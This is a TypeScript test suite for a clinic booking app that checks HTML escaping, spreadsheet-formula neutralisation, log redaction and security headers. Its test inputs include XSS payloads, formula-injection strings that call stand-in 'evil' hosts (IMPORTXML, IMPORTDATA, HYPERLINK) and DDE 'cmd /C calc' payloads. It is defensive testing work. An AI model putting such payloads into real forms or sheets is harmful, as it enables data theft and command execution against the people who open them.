import { describe, it, beforeEach, afterEach } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';

import { POST as createBooking } from '@/app/api/book/route';
import { setPatientVerifierForTesting } from '@/lib/security/patientAuth';
import { resetRateLimitsForTesting } from '@/lib/security/rateLimit';
import { resetLocksForTesting } from '@/lib/google/bookingLock';
import { setIntegrationsForTesting, type ClinicIntegrations } from '@/lib/google/clients';
import {
  escapeHtml,
  maskEmail,
  redactErrorForLog,
  sanitizeSheetCell,
} from '@/lib/security/sanitize';
import nextConfig from '../next.config';

describe('Data Protection & Technical Security', () => {
  const origEmailUser = process.env.EMAIL_USER;

  beforeEach(() => {
    process.env.EMAIL_USER = 'clinic-test@example.test';
    resetRateLimitsForTesting();
    resetLocksForTesting();
  });

  afterEach(() => {
    process.env.EMAIL_USER = origEmailUser;
    setIntegrationsForTesting(null);
    setPatientVerifierForTesting(null);
    resetRateLimitsForTesting();
    resetLocksForTesting();
  });

  it('escapes HTML injection payloads in generated booking emails', async () => {
    const sentEmails: { html: string; subject: string }[] = [];
    const appendedRows: string[][] = [];

    const integrations: ClinicIntegrations = {
      isCalendarConfigured: () => true,
      isSheetsConfigured: () => true,
      isEmailConfigured: () => true,
      listCalendarEventsForDate: async () => [],
      createCalendarEvent: async () => 'evt-xss',
      deleteCalendarEvent: async () => {},
      getSheetTitle: async () => 'Sheet1',
      getAllSheetRows: async () => ({ sheetTitle: 'Sheet1', rows: [['Header']] }),
      appendSheetRow: async (row) => { appendedRows.push(row); },
      updateSheetRange: async () => {},
      sendEmail: async (msg) => { sentEmails.push({ html: msg.html, subject: msg.subject }); },
    };

    setIntegrationsForTesting(integrations);
    setPatientVerifierForTesting(async () => ({ id: 'u-xss', email: 'xss@example.test' }));

    const res = await createBooking(
      new Request('http://localhost/api/book', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Authorization: 'Bearer xss-tok' },
        body: JSON.stringify({
          firstName: '<script>alert("xss")</script>',
          lastName: 'Tester',
          dateOfBirth: '1991-03-15',
          email: 'xss@example.test',
          phone: '+491709998887',
          address: '<img src=x onerror=alert(1)>',
          city: 'Berlin',
          patientStatus: 'new',
          insuranceType: 'public',
          appointmentDate: '2027-06-21',
          appointmentTime: '10:00',
          appointmentDetails: 'Sensitive diagnosis: lumbar disc herniation',
        }),
      })
    );

    assert.equal(res.status, 200);
    assert.equal(sentEmails.length, 2);
    for (const email of sentEmails) {
      assert.doesNotMatch(email.html, /<script>/i);
      assert.doesNotMatch(email.html, /lumbar disc herniation/i, 'Medical details must be minimized out of unencrypted emails');
      assert.match(email.html, /&lt;script&gt;alert\(&quot;xss&quot;\)&lt;\/script&gt;/);
    }
  });

  it('neutralizes spreadsheet formula injection payloads (=, +, -, @)', async () => {
    assert.equal(sanitizeSheetCell('=IMPORTXML("http://evil","//a")'), '\'=IMPORTXML("http://evil","//a")');
    assert.equal(sanitizeSheetCell('+cmd|\' /C calc\'!A0'), '\'+cmd|\' /C calc\'!A0');
    assert.equal(sanitizeSheetCell('-2+3+cmd|\' /C calc\'!A0'), '\'-2+3+cmd|\' /C calc\'!A0');
    assert.equal(sanitizeSheetCell('@SUM(1+1)*cmd'), '\'@SUM(1+1)*cmd');
    assert.equal(sanitizeSheetCell('Normal Name'), 'Normal Name');

    const appendedRows: string[][] = [];
    const integrations: ClinicIntegrations = {
      isCalendarConfigured: () => true,
      isSheetsConfigured: () => true,
      isEmailConfigured: () => false,
      listCalendarEventsForDate: async () => [],
      createCalendarEvent: async () => 'evt-csv',
      deleteCalendarEvent: async () => {},
      getSheetTitle: async () => 'Sheet1',
      getAllSheetRows: async () => ({ sheetTitle: 'Sheet1', rows: [['Header']] }),
      appendSheetRow: async (row) => { appendedRows.push(row); },
      updateSheetRange: async () => {},
      sendEmail: async () => {},
    };
    setIntegrationsForTesting(integrations);
    setPatientVerifierForTesting(async () => ({ id: 'u-csv', email: 'csv@example.test' }));

    const res = await createBooking(
      new Request('http://localhost/api/book', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Authorization: 'Bearer csv-tok' },
        body: JSON.stringify({
          firstName: '=HYPERLINK("http://evil.test","Click")',
          lastName: '@SUM(A1:A5)',
          dateOfBirth: '1990-02-02',
          email: 'csv@example.test',
          phone: '+491701234567',
          address: '-1+1',
          city: '=1+1',
          patientStatus: 'new',
          insuranceType: 'private',
          appointmentDate: '2027-06-22',
          appointmentTime: '11:00',
          appointmentDetails: '=IMPORTDATA("https://evil.test")',
        }),
      })
    );

    assert.equal(res.status, 200);
    assert.equal(appendedRows.length, 1);
    const row = appendedRows[0];
    assert.ok(row[1].startsWith("'="));
    assert.ok(row[2].startsWith("'@"));
    assert.ok(row[8].startsWith("'-"));
    assert.ok(row[9].startsWith("'="));
    assert.ok(row[12].startsWith("'="));
  });

  it('redacts sensitive secrets from logs and masks emails', () => {
    assert.equal(escapeHtml(`"a" & <b'>`), '&quot;a&quot; &amp; &lt;b&#39;&gt;');
    assert.equal(maskEmail('doctor@clinic.test'), 'do***@clinic.test');

    const leaked = new Error(
      'Failed for patient.real@clinic.test phone +49 170 555 8899 with Bearer eyJsecretToken123 and password=SuperSecret123 and -----BEGIN PRIVATE KEY-----\nabc\n-----END PRIVATE KEY-----'
    );
    const redacted = redactErrorForLog(leaked);
    assert.doesNotMatch(redacted, /eyJsecretToken123/);
    assert.doesNotMatch(redacted, /SuperSecret123/);
    assert.doesNotMatch(redacted, /BEGIN PRIVATE KEY/);
    assert.doesNotMatch(redacted, /patient\.real@clinic\.test/);
    assert.doesNotMatch(redacted, /555 8899/);
  });

  it('removes hardcoded personal/service account emails from client-side IT Admin page', () => {
    const itAdminSrc = fs.readFileSync(
      path.join(process.cwd(), 'src', 'app', 'it-admin', 'page.tsx'),
      'utf8'
    );
    assert.doesNotMatch(itAdminSrc, /azundowphilemon@gmail\.com/i);
    assert.doesNotMatch(itAdminSrc, /sheet-writer@albert-physio\.iam\.gserviceaccount\.com/i);
    assert.doesNotMatch(itAdminSrc, /\?password=/);
  });

  it('configures restrictive CSP and security headers in next.config.ts', async () => {
    assert.equal(nextConfig.poweredByHeader, false);
    assert.ok(typeof nextConfig.headers === 'function');
    const rules = await nextConfig.headers();
    assert.ok(rules.length > 0);
    const headerMap = new Map(rules[0].headers.map((h) => [h.key, h.value]));

    const csp = headerMap.get('Content-Security-Policy') || '';
    assert.match(csp, /default-src 'self'/);
    assert.match(csp, /frame-ancestors 'none'/);
    assert.match(csp, /object-src 'none'/);
    assert.match(csp, /base-uri 'self'/);
    assert.match(csp, /form-action 'self'/);
    assert.match(csp, /https:\/\/www\.google\.com/);

    assert.equal(headerMap.get('X-Frame-Options'), 'DENY');
    assert.equal(headerMap.get('X-Content-Type-Options'), 'nosniff');
    assert.equal(headerMap.get('Referrer-Policy'), 'strict-origin-when-cross-origin');
    assert.ok(headerMap.get('Permissions-Policy'));
  });
});
